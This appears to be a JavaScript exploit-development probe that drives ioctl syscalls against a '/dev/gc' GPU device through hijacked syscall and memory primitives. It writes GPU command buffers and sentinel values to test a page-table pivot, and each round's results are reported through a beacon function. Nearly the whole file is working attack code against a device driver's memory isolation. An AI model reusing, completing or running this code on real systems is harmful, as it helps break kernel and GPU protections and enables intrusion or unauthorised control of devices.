// probe468 — vmid1 PT pivot, with the probe356 frame/read timing:
//   frame -> CLOSE in round N, then READ (0x40108129) in round N+1.
// probe467 read the oracle in the same round and saw the previous value.
//
// Plan:
//   R1  copy 0x28ed -> 0x226e frame, CLOSE       R2  READ (baseline = 5)
//   R3..R8 write the 6-dword COPY_DATA IB to 0xf800144000
//   R9  write sentinel A 0x12345678 at +0x100
//   R10 write sentinel B 0xAAAAAAAA at +0x200
//   R11 READ (flush writes)
//   R12 TC-read B -> 0x226e                      R13 READ (expect 0xAAAAAAAA)
//   R14 SET 0x28ed = 0x64de0005 frame, CLOSE     R15 READ (flush SET)
//   R16 submit 0xc0108102 (IB at 0xf800144000)   R17 READ (expect 0x12345678)
//   R18 summary
// IB = {0xc0044000, 0x00100002, 0xf800144100, 0, 0x226e, 0}
globalThis.POC_ROUNDS = 19;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133, SUBMIT = 0xc0108102;
const IB_LO = 0x00144000, IB_HI = 0x000000f8;
const A_LO = 0x00144100, B_LO = 0x00144200;
const IB = [0xc0044000, 0x00100002, A_LO, IB_HI, 0x0000226e, 0x00000000];
let P = 0, F = 0, C = 0, ro = 0, fd = -1, submitBuf = 0, ibRec = 0;
let baseline = -1, sentinelB = -1, post = -1, subRet = -2, subErr = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
function wrframe(value, lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function tcread(lo, hi) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function copyreg(src) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src); write32(F + 0x14, 0); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function setset(reg, value) {
  zero(F); ibtail(F);
  write32(F + 0x04, 0xc0016800);
  write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value);
  write32(F + 0x10, 0xc0031000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  submitBuf = malloc(0x10);
  write32(submitBuf + 0, 0); write32(submitBuf + 4, 1);
  ibRec = malloc(0x10);
  write32(ibRec + 0, 0xc0023f00); write32(ibRec + 4, IB_LO); write32(ibRec + 8, IB_HI); write32(ibRec + 12, 6);
  write64(submitBuf + 8, BigInt(ibRec));
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyreg(0x28ed); return [FR('c'), CL('cx'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('rbase'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R >= 3 && R <= 8) { const i = R - 3; wrframe(IB[i], IB_LO + i * 4, IB_HI); return [FR('w' + i), CL('x' + i), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 9) { wrframe(0x12345678, A_LO, IB_HI); return [FR('wa'), CL('xa'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 10) { wrframe(0xAAAAAAAA, B_LO, IB_HI); return [FR('wb'), CL('xb'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 11) return [RD('rflush'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 12) { tcread(B_LO, IB_HI); return [FR('cb'), CL('xcb'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 13) return [RD('rb'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 14) { setset(0x28ed, 0x64de0005); return [FR('set'), CL('xset'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 15) return [RD('rs'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 16) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, submitBuf], tag: 'sub' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 17) return [RD('rpost'), { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P468O', `fd=${fd}`); return false; }
  if (R === 2) { baseline = oracle(); beacon('P468A', `28ed=0x${baseline.toString(16)}`); return false; }
  if (R === 11) { beacon('P468F', `flush=0x${oracle().toString(16)}`); return false; }
  if (R === 13) { sentinelB = oracle(); beacon('P468B', `tcB=0x${sentinelB.toString(16)}`); return false; }
  if (R === 15) { beacon('P468S', `afterSet=0x${oracle().toString(16)}`); return false; }
  if (R === 16) {
    subRet = n(v[1]);
    try { const ep = BigInt.asIntN(64, v[2]); if (ep > 0n) subErr = read_uint32(read_memory(Number(ep), 4, 'P468E'), 0); } catch (e) {}
    return false;
  }
  if (R === 17) { post = oracle(); beacon('P468C', `post=0x${post.toString(16)}|sub=${subRet}/e${subErr}`); return false; }
  if (R === 18) {
    const ok = post === 0x12345678 ? 1 : 0;
    beacon('P468', `28ed=0x${baseline.toString(16)}|tcB=0x${sentinelB.toString(16)}|post=0x${post.toString(16)}|sub=${subRet}/e${subErr}|ok=${ok}`);
    return false;
  }
  return false;
}
function poc_finish() {}
